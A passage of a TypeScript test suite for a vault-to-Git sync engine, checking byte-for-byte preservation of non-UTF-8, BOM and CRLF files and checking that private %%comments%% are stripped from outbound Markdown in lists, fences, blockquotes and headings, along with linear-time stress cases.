			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T15:01:00Z'),
			});
			const res = await eng.executeSync(mapping, target);
			expect(res.status).toBe('error');
			expect(res.message).toContain('Simulated network timeout');
			expect(res.message).not.toContain('Automatic rollback failed');
			expect(res.message).not.toContain('Automatic rollback skipped');
			expect(v.folderExists('Notes')).toBe(false);
		}
	});

	it('Round-26 R26-1..R26-3: preserves Windows-1252 and UTF-8 BOM files byte-for-byte, tracks list/tab-indented fences and list boundaries in markdown-pipeline, and blocks NUL/non-UTF-8 Markdown at privacy gate', async () => {
		// R26-1: Windows-1252 CSV (0xFC = ü) and UTF-8 BOM file pull cleanly and never trigger spurious re-encoding push on next sync
		{
			const win1252Bytes = new Uint8Array([0x4d, 0xfc, 0x6c, 0x6c, 0x65, 0x72, 0x2c, 0x31, 0x0a]); // "Müller,1\n" in Win-1252
			const bomTextBytes = new Uint8Array([0xef, 0xbb, 0xbf, ...utf8ToBytes('# BOM Note\nBody\n')]);
			const winSha = await gitBlobSha1Hex(win1252Bytes);
			const bomSha = await gitBlobSha1Hex(bomTextBytes);

			const p = new MockProvider();
			p.blobs.set(winSha, win1252Bytes);
			p.blobs.set(bomSha, bomTextBytes);
			p.branches.set('main', {
				commitSha: 'commit-encoding-1',
				files: new Map([
					['kunden.csv', { sha: winSha, bytes: win1252Bytes }],
					['bom-note.md', { sha: bomSha, bytes: bomTextBytes }],
				]),
			});

			for (const profile of ['none', 'github-commonmark'] as const) {
				const v = new MemoryVault();
				await v.ensureFolder('Notes');
				const { mapping, target } = makeMapping({ transformProfile: profile });
				const d = createDefaultPersistedData();
				d.settings.mappings = [mapping];
				const eng = new GitWeaveSyncEngine({
					vault: v,
					getPersistedData: () => d,
					savePersistedData: (next) => {
						Object.assign(d, next);
						return Promise.resolve();
					},
					getProvider: () => Promise.resolve(p),
					getE2eePassphrase: () => Promise.resolve(null),
					now: () => new Date('2026-12-24T15:10:00Z'),
				});
				const first = await eng.executeSync(mapping, target);
				expect(first.status).toBe('synced');
				expect(Array.from(await v.readBinary('Notes/kunden.csv'))).toEqual(Array.from(win1252Bytes));
				expect(Array.from(await v.readBinary('Notes/bom-note.md'))).toEqual(Array.from(bomTextBytes));

				// Second sync with no local edits must be clean noop (zero spurious push-update)
				const secondDry = await eng.computeDryRun(mapping, target);
				expect(secondDry.plan.operations.find((o) => o.path === 'kunden.csv')?.kind).toBe('unchanged');
				expect(secondDry.plan.operations.find((o) => o.path === 'bom-note.md')?.kind).toBe('unchanged');
			}
		}

		// R26-2: list-indented fences (Leak A), tab-indented fences in lists (Leak B), truncation inside tab-indented fence, and adjacent list items with stray backticks
		{
			// Leak A: 10. ```bash closed by 4-space ```
			const leakA = [
				'10. ```bash',
				'    echo hi',
				'    ```',
				'',
				'Follow-up %%internal: customer X is churning%% and [[Link]].',
			].join('\n');
			const outA = transformMarkdownOutbound(leakA, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outA.content).not.toContain('customer X');
			expect(outA.content).toContain('[Link](Link.md)');

			// Leak B: tab-indented fences inside bullet list item
			const leakB = [
				'- step',
				'\t```bash',
				'\techo a',
				'',
				'\techo b',
				'\t```',
				'\t%%internal note%%',
				'\t```bash',
				'\techo c',
				'\t```',
			].join('\n');
			const outB = transformMarkdownOutbound(leakB, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outB.content).not.toContain('internal note');
			expect(outB.content).toContain('\techo a');
			expect(outB.content).toContain('\techo c');

			// Truncation: tab-indented fence containing blank line + `for %%i` must stay literal and not truncate tail
			const truncInput = [
				'- step',
				'\t```bat',
				'\techo a',
				'',
				'\tfor %%i in (*) do echo x',
				'\t```',
				'Public paragraph after fence.',
			].join('\n');
			const outTrunc = transformMarkdownOutbound(truncInput, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outTrunc.content).toContain('for %%i in (*) do echo x');
			expect(outTrunc.content).toContain('Public paragraph after fence.');

			// Adjacent list items with stray backticks must NOT pair across list items to shield %%secret%%
			const adjacentLists = ['- a ` b %%secret%%', '- c ` d'].join('\n');
			const outAdj = transformMarkdownOutbound(adjacentLists, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outAdj.content).not.toContain('secret');
			expect(outAdj.content).toContain('- c ` d');
		}

		// R26-3: PowerShell UTF-16LE Markdown (with NUL bytes) is blocked by privacy gate instead of pushed unchecked
		{
			const utf16Text = '---\nprivate: true\n---\nTOKEN=ghp_1234567890abcdef1234567890abcdef1234\n';
			const utf16Bytes = new Uint8Array(2 + utf16Text.length * 2);
			utf16Bytes[0] = 0xff;
			utf16Bytes[1] = 0xfe;
			for (let idx = 0; idx < utf16Text.length; idx += 1) {
				const code = utf16Text.charCodeAt(idx);
				utf16Bytes[2 + idx * 2] = code & 0xff;
				utf16Bytes[2 + idx * 2 + 1] = (code >> 8) & 0xff;
			}
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/powershell-utf16.md', utf16Bytes);
			const p = new MockProvider();
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T15:11:00Z'),
			});
			const dry = await eng.computeDryRun(mapping, target);
			const op = dry.plan.operations.find((o) => o.path === 'powershell-utf16.md');
			expect(op?.kind).toBe('excluded-by-gate');
			expect(op?.reason).toMatch(/UTF-8/i);
			const exec = await eng.executeSync(mapping, target);
			expect(exec.status).toBe('noop');
			expect(p.commitCalls).toHaveLength(0);
		}
	});

	it('Round-27 R27-1..R27-5: handles > inside list fences, quote-in-list, ATX/Setext heading boundaries, tab-after-quote fences, non-UTF-8/BOM issue notes, and CRLF transform preservation without re-pull loops', async () => {
		// R27-1: `>` line inside a list-nested fence and blockquote inside list (`- > ``` `)
		{
			const listFenceWithGt = [
				'- Run this:',
				'  ```sh',
				'  > npm test',
				'  ```',
				'  %%secret%%',
			].join('\n');
			const outGt = transformMarkdownOutbound(listFenceWithGt, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outGt.content).toContain('> npm test');
			expect(outGt.content).not.toContain('secret');

			const quoteInList = [
				'- > ```sh',
				'  > echo ok',
				'  > ```',
				'  > %%secret%%',
			].join('\n');
			const outQil = transformMarkdownOutbound(quoteInList, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outQil.content).toContain('echo ok');
			expect(outQil.content).not.toContain('secret');
		}

		// R27-2: ATX heading and Setext `===` underline stop backtick matching across blocks
		{
			const atxInput = ['# Using the ` key', '%%secret%% press ` twice'].join('\n');
			const outAtx = transformMarkdownOutbound(atxInput, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outAtx.content).not.toContain('secret');
			expect(outAtx.content).toContain('press ` twice');

			const setextInput = ['Using the ` key', '===', '%%secret%% press ` twice'].join('\n');
			const outSetext = transformMarkdownOutbound(setextInput, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outSetext.content).not.toContain('secret');
			expect(outSetext.content).toContain('press ` twice');
		}

		// R27-5: tab after `> ` starts at col 2 (2 cols <= 3) so fence opens and closes cleanly
		{
			const tabAfterQuote = [
				'> \t```sh',
				'> echo hi',
				'> ```',
				'> %%secret%%',
			].join('\n');
			const outTab = transformMarkdownOutbound(tabAfterQuote, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outTab.content).toContain('echo hi');
			expect(outTab.content).not.toContain('secret');
		}

		// R27-3: Windows-1252 local issue note is skipped without corruption or duplication; UTF-8 BOM issue note preserves BOM
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const { mapping, target } = makeMapping();
			const issueFolder = buildIssueRepoFolder(mapping.localFolder, target.owner, target.repo);
			await v.ensureFolder(issueFolder);
			const asciiFm = [
				'---',
				'gitweave_issue: 50',
				'issue_state: open',
				'issue_remote_state: open',
				'issue_repo: "posido/vault"',
				'---',
				'',
				'Notiz von ',
			].join('\n');
			// "Notiz von Müller\n" in Windows-1252 (0xFC = ü)
			const win1252IssueBytes = new Uint8Array([
				...utf8ToBytes(asciiFm),
				0x4d, 0xfc, 0x6c, 0x6c, 0x65, 0x72, 0x0a,
			]);
			const winPath = `${issueFolder}/issue-50-win1252.md`;
			await v.writeBinary(winPath, win1252IssueBytes);

			const bomIssuePath = `${issueFolder}/issue-51-bom.md`;
			const bomIssueText = `\uFEFF${formatIssueNoteMarkdown(
				{
					number: 51,
					title: 'BOM Issue',
					body: 'Old body',
					state: 'open',
					labels: [],
					url: 'https://github.com/posido/vault/issues/51',
					author: 'posido',
					updatedAt: '2026-12-24T10:00:00Z',
				},
				'posido/vault',
			)}`;
			await v.writeBinary(bomIssuePath, utf8ToBytes(bomIssueText));

			const p = new MockProvider();
			p.issues.set(50, {
				number: 50,
				title: 'Win1252',
				body: 'Updated remote body 50',
				state: 'open',
				labels: [],
				url: 'https://github.com/posido/vault/issues/50',
				author: 'posido',
				updatedAt: '2026-12-24T15:20:00Z',
			});
			p.issues.set(51, {
				number: 51,
				title: 'BOM Issue',
				body: 'Updated remote body 51',
				state: 'open',
				labels: [],
				url: 'https://github.com/posido/vault/issues/51',
				author: 'posido',
				updatedAt: '2026-12-24T15:20:00Z',
			});

			const summary = await syncRepositoryIssues({ vault: v, provider: p, mapping, target, includeClosed: false });
			expect(summary.skipped).toBe(1);
			expect(summary.imported).toBe(0);
			expect(summary.updatedLocal).toBe(1);
			// Windows-1252 bytes are completely untouched and no duplicate issue-50 note was created
			expect(Array.from(await v.readBinary(winPath))).toEqual(Array.from(win1252IssueBytes));
			expect(v.listFilesUnder(issueFolder)).toHaveLength(2);
			// UTF-8 BOM on issue-51 is preserved
			const bomAfter = await v.readBinary(bomIssuePath);
			expect(bomAfter[0]).toBe(0xef);
			expect(bomAfter[1]).toBe(0xbb);
			expect(bomAfter[2]).toBe(0xbf);
			expect(bytesToUtf8(bomAfter)).toContain('Updated remote body 51');
		}

		// R27-4: CRLF remote note preserves CRLF on pull (no spurious push in bidirectional, no re-pull loop in pull-only)
		{
			const crlfPlain = '# Hello\r\nPlain CRLF note\r\n';
			const crlfLink = '# Assets\r\n![logo.png](assets/logo.png)\r\n';
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'plain.md', crlfPlain, 'commit-crlf-1');
			await p.seedRemoteFile('main', 'linked.md', crlfLink, 'commit-crlf-1');

			// Bidirectional: plain CRLF note keeps CRLF and next sync is clean unchanged
			{
				const v = new MemoryVault();
				await v.ensureFolder('Notes');
				const { mapping, target } = makeMapping({ transformProfile: 'github-commonmark', direction: 'bidirectional' });
				const d = createDefaultPersistedData();
				d.settings.mappings = [mapping];
				const eng = new GitWeaveSyncEngine({
					vault: v,
					getPersistedData: () => d,
					savePersistedData: (next) => {
						Object.assign(d, next);
						return Promise.resolve();
					},
					getProvider: () => Promise.resolve(p),
					getE2eePassphrase: () => Promise.resolve(null),
					now: () => new Date('2026-12-24T15:21:00Z'),
				});
				const first = await eng.executeSync(mapping, target);
				expect(first.status).toBe('synced');
				expect(bytesToUtf8(await v.readBinary('Notes/plain.md'))).toBe(crlfPlain);
				expect(bytesToUtf8(await v.readBinary('Notes/linked.md'))).toBe('# Assets\r\n![[Notes/assets/logo.png]]\r\n');

				const secondDry = await eng.computeDryRun(mapping, target);
				expect(secondDry.plan.operations.find((o) => o.path === 'plain.md')?.kind).toBe('unchanged');
				expect(secondDry.plan.operations.find((o) => o.path === 'linked.md')?.kind).toBe('unchanged');
			}

			// Pull-only: both plain CRLF AND inbound-rewritten `![Custom Alt](assets/logo.png)` stay `unchanged` on next sync (zero infinite re-pull loop)
			{
				const v = new MemoryVault();
				await v.ensureFolder('Notes');
				const { mapping, target } = makeMapping({ transformProfile: 'github-commonmark', direction: 'pull-only' });
				const d = createDefaultPersistedData();
				d.settings.mappings = [mapping];
				const eng = new GitWeaveSyncEngine({
					vault: v,
					getPersistedData: () => d,
					savePersistedData: (next) => {
						Object.assign(d, next);
						return Promise.resolve();
					},
					getProvider: () => Promise.resolve(p),
					getE2eePassphrase: () => Promise.resolve(null),
					now: () => new Date('2026-12-24T15:22:00Z'),
				});
				const first = await eng.executeSync(mapping, target);
				expect(first.status).toBe('synced');
				expect(first.appliedPulls).toBe(2);

				const secondDry = await eng.computeDryRun(mapping, target);
				expect(secondDry.plan.operations.find((o) => o.path === 'plain.md')?.kind).toBe('unchanged');
				expect(secondDry.plan.operations.find((o) => o.path === 'linked.md')?.kind).toBe('unchanged');
			}
		}
	});

	it('Round-28 R28-1..R28-4: keeps stepper synced after multi-line comments, aborts on non-UTF-8 gitweave.ignore, preserves irreversible inbound image links, and runs linearly on large paragraphs', async () => {
		// R28-1: multi-line comments inside paragraph, list item, and blockquoted list keep container/paragraph state consistent
		{
			const scenA = ['text %%a', 'b%%', '    more %%secret%%'].join('\n');
			const outA = transformMarkdownOutbound(scenA, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outA.content).not.toContain('secret');
			expect(outA.content).toContain('text');
			expect(outA.content).toContain('more');

			const scenB = ['- item %%a', 'b%% tail', '', '    para %%secret%%'].join('\n');
			const outB = transformMarkdownOutbound(scenB, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outB.content).not.toContain('secret');
			expect(outB.content).toContain('para');

			const scenC = ['> 10. item %%a', '> b%%', '>', '>     para %%secret%%'].join('\n');
			const outC = transformMarkdownOutbound(scenC, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outC.content).not.toContain('secret');
			expect(outC.content).toContain('para');

			// ATX heading followed by indented code still keeps indented code literal
			const atxThenCode = ['# Heading %%a', 'b%%', '    indented %%keep%%'].join('\n');
			const outAtxCode = transformMarkdownOutbound(atxThenCode, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outAtxCode.content).toContain('    indented %%keep%%');
		}

		// R28-2: non-UTF-8 gitweave.ignore (UTF-16LE / Windows-1252) aborts sync instead of silently uploading excluded files; UTF-8 BOM works
		{
			const utf16Ignore = 'Private/\n';
			const utf16Bytes = new Uint8Array(2 + utf16Ignore.length * 2);
			utf16Bytes[0] = 0xff;
			utf16Bytes[1] = 0xfe;
			for (let idx = 0; idx < utf16Ignore.length; idx += 1) {
				const code = utf16Ignore.charCodeAt(idx);
				utf16Bytes[2 + idx * 2] = code & 0xff;
				utf16Bytes[2 + idx * 2 + 1] = (code >> 8) & 0xff;
			}
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/gitweave.ignore', utf16Bytes);
			await v.writeBinary('Notes/Private/secret.md', utf8ToBytes('# Secret'));
			const p = new MockProvider();
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: () => Promise.resolve(),
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
			});
			const dry = await eng.computeDryRun(mapping, target);
			expect(dry.plan.aborted?.code).toBe('INVALID_IGNORE_FILE');

			// UTF-8 BOM gitweave.ignore must properly exclude Private/
			const bomIgnoreBytes = new Uint8Array([0xef, 0xbb, 0xbf, ...utf8ToBytes('Private/\n')]);
			await v.writeBinary('Notes/gitweave.ignore', bomIgnoreBytes);
			const dryBom = await eng.computeDryRun(mapping, target);
			expect(dryBom.plan.aborted).toBeNull();
			expect(dryBom.plan.operations.find((o) => o.path === 'Private/secret.md')).toBeUndefined();
		}

		// R28-3: inbound image rewrite preserves irreversible subfolder/custom-alt links so bidirectional sync never pushes broken links
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const p = new MockProvider();
			const remoteNote = '# Diagrams\n![Architecture](assets/sub/a.png)\n![Custom](assets/b.png)\n![c.png](assets/c.png)\n';
			await p.seedRemoteFile('main', 'diagrams.md', remoteNote, 'commit-img-1');
			const { mapping, target } = makeMapping({ transformProfile: 'github-commonmark', direction: 'bidirectional' });
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T15:30:00Z'),
			});
			const pull = await eng.executeSync(mapping, target);
			expect(pull.status).toBe('synced');
			const local = bytesToUtf8(await v.readBinary('Notes/diagrams.md'));
			expect(local).toContain('![Architecture](assets/sub/a.png)');
			expect(local).toContain('![Custom](assets/b.png)');
			expect(local).toMatch(/!\[\[(?:Notes\/)?assets\/c\.png\]\]/);

			// Next sync must be clean unchanged with zero spurious push-update
			const nextDry = await eng.computeDryRun(mapping, target);
			expect(nextDry.plan.operations.find((o) => o.path === 'diagrams.md')?.kind).toBe('unchanged');
		}

		// R28-4: 20,000 consecutive non-blank lines stay strictly linear O(N) without freezing
		{
			const bigParagraph = Array.from({ length: 20_000 }, (_, idx) => `log line ${idx} value`).join('\n');
			const startMs = Date.now();
			const res = transformMarkdownOutbound(bigParagraph, {
				profile: 'github-commonmark',
				noteRelativePath: 'big.md',
				assetRemoteDir: 'assets',
			});
			const elapsedMs = Date.now() - startMs;
			expect(res.content).toBe(bigParagraph);
			expect(elapsedMs).toBeLessThan(2000);
		}
	});

	it('Round-29 R29-1..R29-4: keeps comment-only list items open across blanks, strips indented same-line tails after multi-line comments, and runs strictly O(N) on large fenced logs and repeated multi-line comments', () => {
		// R29-1: list items (and blockquoted list items) containing only a comment keep later indented paragraphs out of code mode
		{
			const singleLineList = ['- %%private note%%', '', '\tFollow-up text %%secret%%'].join('\n');
			const outSingle = transformMarkdownOutbound(singleLineList, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outSingle.content).not.toContain('private note');
			expect(outSingle.content).not.toContain('secret');
			expect(outSingle.content).toContain('Follow-up text');

			const multiLineList = ['- %%a', 'b%%', '', '    para %%secret%%'].join('\n');
			const outMulti = transformMarkdownOutbound(multiLineList, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outMulti.content).not.toContain('secret');
			expect(outMulti.content).toContain('para');

			const quotedList = ['> - %%private note%%', '>', '> \tFollow-up %%secret%%'].join('\n');
			const outQuoted = transformMarkdownOutbound(quotedList, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outQuoted.content).not.toContain('private note');
			expect(outQuoted.content).not.toContain('secret');
			expect(outQuoted.content).toContain('Follow-up');
		}

		// R29-2: indented tail on the closing line of a multi-line comment is not treated as 4-column indented code
		{
			const tabTail = ['%%a', 'b%%\tvisible %%secret%%'].join('\n');
			const outTab = transformMarkdownOutbound(tabTail, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outTab.content).not.toContain('secret');
			expect(outTab.content).toContain('visible');

			const headingTail = ['# Heading %%a', 'b%%     tail %%secret%%'].join('\n');
			const outHeading = transformMarkdownOutbound(headingTail, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outHeading.content).not.toContain('secret');
			expect(outHeading.content).toContain('# Heading');
			expect(outHeading.content).toContain('tail');
		}

		// R29-3: 50,000-line fenced log note runs in strictly linear time (no cons-string flattening)
		{
			const fencedLines = ['```log'];
			for (let idx = 0; idx < 50_000; idx += 1) {
				fencedLines.push(`2026-12-24T15:40:00Z INFO event=${idx} payload=ok`);
			}
			fencedLines.push('```');
			const bigLog = fencedLines.join('\n');
			const startMs = Date.now();
			const outLog = transformMarkdownOutbound(bigLog, {
				profile: 'github-commonmark',
				noteRelativePath: 'big-log.md',
				assetRemoteDir: 'assets',
			});
			expect(outLog.content).toBe(bigLog);
			expect(Date.now() - startMs).toBeLessThan(2000);
		}

		// R29-4: 5,000 repeated multi-line comments in one paragraph run strictly O(N)
		{
			const repeated = Array.from({ length: 5_000 }, (_, idx) => `a${idx} %%x\ny%% b${idx}`).join('\n');
			const startMs = Date.now();
			const outRep = transformMarkdownOutbound(repeated, {
				profile: 'github-commonmark',
				noteRelativePath: 'comments.md',
				assetRemoteDir: 'assets',
			});
			expect(outRep.content).not.toContain('%%');
			expect(outRep.content).toContain('a0');
			expect(outRep.content).toContain('b4999');
			expect(Date.now() - startMs).toBeLessThan(2000);
		}
	});

	it('Round-30 R30-1..R30-5: handles comment-only bullets after paragraphs, preserves list indentation across multi-line comments, and stays strictly O(N) on comment-only paragraphs, long single lines, and long whitespace runs', () => {
		// R30-1: comment-only bullets (`-`, `*`, `+`) after an open paragraph or nested with tabs keep list containers open
		{
			const afterPara = ['Intro:', '- %%private note%%', '', '\tFollow-up %%secret%%'].join('\n');
			const outAfterPara = transformMarkdownOutbound(afterPara, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outAfterPara.content).not.toContain('private note');
			expect(outAfterPara.content).not.toContain('secret');
			expect(outAfterPara.content).toContain('Follow-up');

			const starAfterPara = ['Intro:', '* %%private note%%', '', '\tFollow-up %%secret%%'].join('\n');
			const outStar = transformMarkdownOutbound(starAfterPara, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outStar.content).not.toContain('secret');

			const nestedTab = ['- a', '\t- %%note%%', '', '\t\tFollow-up %%secret%%'].join('\n');
			const outNested = transformMarkdownOutbound(nestedTab, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outNested.content).not.toContain('secret');
			expect(outNested.content).toContain('Follow-up');
		}

		// R30-2: indentation before a multi-line comment inside a list item is preserved so the list stays open
		{
			const listIndentedComment = ['- a', '', '  %%x', 'y%% tail', '', '\tpara %%secret%%'].join('\n');
			const outListIndent = transformMarkdownOutbound(listIndentedComment, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outListIndent.content).not.toContain('secret');
			expect(outListIndent.content).toContain('  tail');
			expect(outListIndent.content).toContain('para');
		}

		// R30-3: repeated comment-only multi-line blocks (`%%a\nb%%\n` and `%%a\nb%% `) stay O(N)
		{
			const onlyCommentsNl = '%%a\nb%%\n'.repeat(5_000);
			const t1 = Date.now();
			const out1 = transformMarkdownOutbound(onlyCommentsNl, {
				profile: 'github-commonmark',
				noteRelativePath: 'only-comments.md',
				assetRemoteDir: 'assets',
			});
			expect(out1.content).toBe('');
			expect(Date.now() - t1).toBeLessThan(2000);

			const onlyCommentsSpace = '%%a\nb%% '.repeat(5_000);
			const t2 = Date.now();
			const out2 = transformMarkdownOutbound(onlyCommentsSpace, {
				profile: 'github-commonmark',
				noteRelativePath: 'only-comments-sp.md',
				assetRemoteDir: 'assets',
			});
			expect(out2.content).not.toContain('%%');
			expect(Date.now() - t2).toBeLessThan(2000);
		}

		// R30-4 & R30-5: 10,000 single-line comments on one long line and 100k spaces before text + multi-line comment stay O(N)
		{
			const longOneLine = 'x %%a%% '.repeat(10_000);
			const t3 = Date.now();
			const out3 = transformMarkdownOutbound(longOneLine, {
				profile: 'github-commonmark',
				noteRelativePath: 'one-line.md',
				assetRemoteDir: 'assets',
			});
			expect(out3.content).not.toContain('%%');
			expect(Date.now() - t3).toBeLessThan(2000);

			const hugeSpaces = `a${' '.repeat(100_000)}b %%x\ny%%`;
			const t4 = Date.now();
			const out4 = transformMarkdownOutbound(hugeSpaces, {
				profile: 'github-commonmark',
				noteRelativePath: 'spaces.md',
				assetRemoteDir: 'assets',
			});
			expect(out4.content).not.toContain('%%');
			expect(out4.content.endsWith('b')).toBe(true);
			expect(Date.now() - t4).toBeLessThan(2000);
		}
	});

	it('Round-31 R31-1: preserves exact source list indentation and paragraph state when comments precede trailing spaces or text', () => {
		// Scenario A: three trailing spaces after comment on list marker line
		{
			const input = ['- %%a%%   ', '', '    %%secret%%'].join('\n');
			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).not.toContain('secret');
		}

		// Four-comment variant without trailing spaces
		{
			const input = ['- %%a%% %%b%% %%c%% %%d%%', '', '    %%secret%%'].join('\n');
			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).not.toContain('secret');
		}

		// Scenario B: five spaces after comment on list marker line followed by indented continuation
		{
			const input = ['- %%a%%     ', '      %%secret%%'].join('\n');
			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).not.toContain('secret');
		}

		// Scenario C: multi-line comment after wide marker padding (4 spaces after `-`)
		{
			const input = ['-    %%a', 'b%%', '', '      %%secret%%'].join('\n');
			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).not.toContain('secret');
		}

		// Adjacent case: multiple comments before text on a list line or indented paragraph line
		{
			const listBeforeText = ['- %%a%% %%b%% %%c%% hello', '', '    %%secret%%'].join('\n');
			const outListText = transformMarkdownOutbound(listBeforeText, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outListText.content).not.toContain('secret');
			expect(outListText.content).toContain('hello');

			const listFiveSpacesBeforeText = ['- %%a%% %%b%% %%c%% %%d%% hello', '      %%secret%%'].join('\n');
			const outListFive = transformMarkdownOutbound(listFiveSpacesBeforeText, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outListFive.content).not.toContain('secret');
			expect(outListFive.content).toContain('hello');

			const indentedPara = ['  %%a%%   hello', '    %%secret%%'].join('\n');
			const outIndentedPara = transformMarkdownOutbound(indentedPara, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outIndentedPara.content).not.toContain('secret');
			expect(outIndentedPara.content).toContain('hello');

			// Stripped comment before backticks never forges a code fence that shields later secrets
			const fakeFenceSingle = ['> %%a%% ```', '> %%secret%%'].join('\n');
			const outFakeSingle = transformMarkdownOutbound(fakeFenceSingle, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outFakeSingle.content).not.toContain('secret');

			const fakeFenceMulti = ['text %%a', 'b%% ```', '%%secret%%'].join('\n');
			const outFakeMulti = transformMarkdownOutbound(fakeFenceMulti, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(outFakeMulti.content).not.toContain('secret');

			// Linear-time stress: 100k leading spaces in open paragraph followed by 5,000 multi-line comments
			const hugePrefixMulti = `para\n${' '.repeat(100_000)}${'%%a\nb%% '.repeat(5_000)}`;
			const tStress = Date.now();
			const outHugeMulti = transformMarkdownOutbound(hugePrefixMulti, {
				profile: 'github-commonmark',
				noteRelativePath: 'stress.md',
				assetRemoteDir: 'assets',
			});
			expect(outHugeMulti.content).not.toContain('%%');
			expect(Date.now() - tStress).toBeLessThan(2000);
		}
	});

	it('Round-32 R32-1 & R32-2: preserves closing-line container prefixes after headings in lists/quotes and prevents double frontmatter stripping with bodyOnly', () => {
		// R32-1: ordered list + ATX heading + multi-line comment with tail
		{
			const input = ['1.  # Heading %%a', '    b%% tail', '', '    para %%secret%%'].join('\n');
			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).not.toContain('secret');
		}

		// R32-1: nested bullet list + ATX heading
		{
			const input = ['- - # Heading %%a', '    b%% tail', '', '    para %%secret%%'].join('\n');
			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).not.toContain('secret');
		}

		// R32-1: blockquote + ordered list + ATX heading
		{
			const input = ['> 1.  # Heading %%a', '>     b%% tail', '>', '>     para %%secret%%'].join('\n');
			const out = transformMarkdownOutbound(input, {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).not.toContain('secret');
		}

		// R32-1: partial-tab quote + list (`>\t`) + ATX heading
		{
			const input = ['> - # Heading %%a', '>\tb%% tail', '>', '>   para %%secret%%'].join('\n');
